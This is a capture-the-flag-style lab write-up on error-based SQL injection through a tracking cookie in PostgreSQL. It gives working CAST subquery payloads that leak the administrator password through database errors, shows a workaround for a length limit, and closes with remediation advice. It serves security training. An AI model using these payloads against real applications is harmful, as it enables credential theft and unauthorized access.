# Lab: Visible Error-Based SQL Injection

## Overview

This laboratory demonstrates an **error-based SQL Injection (SQLi)** vulnerability located in a tracking cookie (`TrackingId`). While the application executes the SQL query in the background without returning query results directly to the page, it reveals detailed database error messages in the HTTP response. By leveraging intentional type casting errors via `CAST()`, sensitive records—including the `administrator` account password—can be exfiltrated directly from database exception messages.

---

## Technical Details & Vulnerability Assessment

* **Vulnerable Parameter:** `TrackingId` cookie


* **Injection Vector:** Unsanitized string concetanation inside an inline SQL query execution.


* **Database Engine:** PostgreSQL


* **Target Table:** `users`

* **Target Columns:** `username`, `password`

* **Target Account:** `administrator`


---

## Exploitation Methodology & Progression

Below is the step-by-step breakdown tracing the vulnerability identification, payload refinement, data extraction, and eventual authentication bypass.

```
       [ Phase 1: Injection Probe ]
                     │
  TrackingId=ABC123' ──► Syntax / Unclosed String Error
                     │
       [ Phase 2: Query Structure ]
                     │
  TrackingId=ABC123' AND 1=1-- ──► Valid Query (No Error)
                     │
       [ Phase 3: Error Exfiltration ]
                     │
  TrackingId=' AND 1=CAST((SELECT ...) AS int)-- ──► Database Type Conversion Error
                     │
       [ Phase 4: Data Leakage ]
                     │
  Leaked Value: "0ca2o1ehzv5r8qh6h24i"
```

---

### Phase 1: Probing & Error Observation

1. **Test Single Quote Injection:**
```http
Cookie: TrackingId=ABC123'
```


* **Result:** The database returns a verbose error message indicating an unclosed string literal `'`. This confirms the input parameter is concatenated directly into a SQL statement without proper escaping or parameterization.




2. **Test Comment Syntax:**
```http
Cookie: TrackingId=ABC123'--
```


* **Result:** The application responds normally (HTTP 200 OK) without errors. Adding `--` successfully comments out the remainder of the server's original SQL query.





---

### Phase 2: Error-Based Payload Construction

Because the query results are not printed on the page, data exfiltration requires forcing a runtime error that includes the result of a subquery inside the error output.

1. **Attempting Data Leak via `CAST()`:**
```http
Cookie: TrackingId=' AND 1=CAST((SELECT username FROM users) AS int)--
```


* **Response Error:**
`ERROR: more than one row returned by a subquery used as an expression`

* **Analysis:** The `CAST(... AS int)` construct forces the database engine to attempt converting string outputs into integers. However, the query fails because `SELECT username FROM users` returns multiple rows.
<figure>
  <img src="./Attempt6.png" alt="Burp Repeater HTTP request modifying the TrackingId cookie with a CAST SQL subquery, returning a subquery row limit error in the response" width="800" />
  <figcaption><em>Figure 1: Injecting a CAST subquery into the TrackingId cookie in Burp Repeater, triggering a subquery expression error when multiple rows are returned.</em></figcaption>
</figure>




2. **Limiting Query Results:**
```http
Cookie: TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```


* **Response Error:**
`ERROR: invalid input syntax for type integer: "administrator"`

* **Analysis:** Adding `LIMIT 1` isolates the first row. The database attempts to cast the string `"administrator"` into an integer, fails, and prints `"administrator"` inside the error message, proving the exfiltration vector.
This screenshot shows adding `LIMIT 1` to the `CAST((SELECT username FROM users LIMIT 1) AS int)` payload, which forces a type conversion error and leaks the username `"administrator"` in the response.

<figure>
  <img src="./Attempt7.png" alt="Burp Repeater request showing a CAST subquery with LIMIT 1 in the TrackingId cookie, resulting in a type conversion error that leaks the administrator username" width="800" />
  <figcaption><em>Figure 2: Adding LIMIT 1 to isolate a single row, triggering an integer type conversion error that leaks the "administrator" username in the database response.</em></figcaption>
</figure>





---

### Phase 3: Targeted Exfiltration & Character Limit Workaround

1. **Attempting Targeted Query (Character Cutoff Error):**
```
Cookie: TrackingId=' AND 1=CAST((SELECT password FROM users WHERE username='administrator') AS int)--
```

* **Response Error:**
`ERROR: syntax error at end of input`
`Position: 97`

* **Analysis:** Appending `WHERE username='administrator'` pushed the payload past the application's strict 97-character length limit. The database truncated the statement at character 97 before reaching the closing syntax (`--`), causing a syntax error.

<figure>
  <img src="./Attempt7-2.png" alt="Burp Repeater request showing a truncated SQL injection payload in the TrackingId cookie, resulting in a syntax error at character position 97" width="800" />
  <figcaption><em>Figure 3: Appending WHERE username='administrator' exceeds the 97-character cookie limit, truncating the payload before comment syntax and triggering a syntax error.</em></figcaption>
</figure>



2. **Truncating Payload Prefix to Fit the Character Limit:**
```
Cookie: TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```


* **Response Error:**
`ERROR: invalid input syntax for type integer: "0ca2o1ehzv5r8qh6h24i"`

* **Result:** Removing the initial tracking ID string freed up enough characters to keep the entire query under the 97-character threshold. The complete query executed, triggering a type casting error that revealed the password `0ca2o1ehzv5r8qh6h24i`.

<figure>
  <img src="./Attempt7-3.png" alt="Burp Repeater request with simplified TrackingId cookie casting password to integer, returning a database error containing the administrator password" width="800" />
  <figcaption><em>Figure 4: Removing the original cookie prefix allows the subquery to fit under 97 characters, executing successfully and leaking the administrator password in the CAST error.</em></figcaption>
</figure>



--------------------------------------


## Verification & Remediation

### Retieved Credentials

* **Username:** `administrator`

* **Password:** `0ca2o1ehzv5r8qh6h24i`


### Solution Verification

1. Navigate to the `/login` page.


2. Submit credentials:
* **Username:** `administrator`

* **Password:** `0ca2o1ehzv5r8qh6h24i`



3. Authentication succeeds, solving the lab.



---

## Prevention & Mitigation

To secure the application against error-based SQL injection:

* **Use Parameterized Queries (Prepared Statements):**
Ensure database queries use bound parameters rather than direct string concatenation for headers, cookies, or input fields.
```python
# Example (Python/Psycopg2 safe pattern):
cursor.execute("SELECT * FROM tracking WHERE tracking_id = %s", (tracking_id,))
```


* **Disable Detailed Error Messages:**
Configure production database and web server settings to suppress verbose stack traces and internal database errors to end users (`display_errors = Off`).